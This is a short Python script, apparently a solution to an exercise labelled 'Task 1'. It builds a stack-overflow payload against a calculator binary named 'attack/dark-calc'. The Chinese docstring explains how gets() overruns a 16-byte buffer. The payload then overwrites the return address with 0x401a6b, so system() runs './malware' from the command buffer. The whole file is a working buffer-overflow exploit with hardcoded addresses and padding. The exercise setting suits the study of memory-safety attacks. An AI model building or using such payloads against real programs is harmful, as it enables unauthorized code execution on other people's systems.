#!/usr/bin/env python3
"""Task 1: 通过栈溢出让 attack/dark-calc 执行同目录下的 ./malware。

input() 的表达式缓冲区只有 16 字节，gets() 不做长度检查，
因此 16 字节缓冲区 + 8 字节 saved rbp = 24 字节之后就是返回地址。

payload 的前 9 个字节写入 "./malware\0"：input() 里的
strcpy(command_buf, expression) 会把它原样复制到全局 command_buf
(0x6030d0)。随后把返回地址改成 eval() 中

    0x401a6b:  mov edi, 0x6030d0
    0x401a70:  call system

这两条指令的起始处，于是 system() 直接执行 command_buf 里的
./malware，跳过了 eval() 原本拼接 "echo $((" ... "))" 的过程。
"""
import struct
import sys


def p64(x: int) -> bytes:
    return struct.pack("<Q", x)


RET_TO_CALL_SYSTEM = 0x401A6B
ARGV0 = b"./malware\x00"
BUFSIZE = 16          # char expression[MAXLEN + 1]
SAVED_RBP = 8         # 距离返回地址还差一个 saved rbp

payload = ARGV0
payload += b"\x90" * (BUFSIZE + SAVED_RBP - len(payload))
payload += p64(RET_TO_CALL_SYSTEM)

sys.stdout.buffer.write(payload)
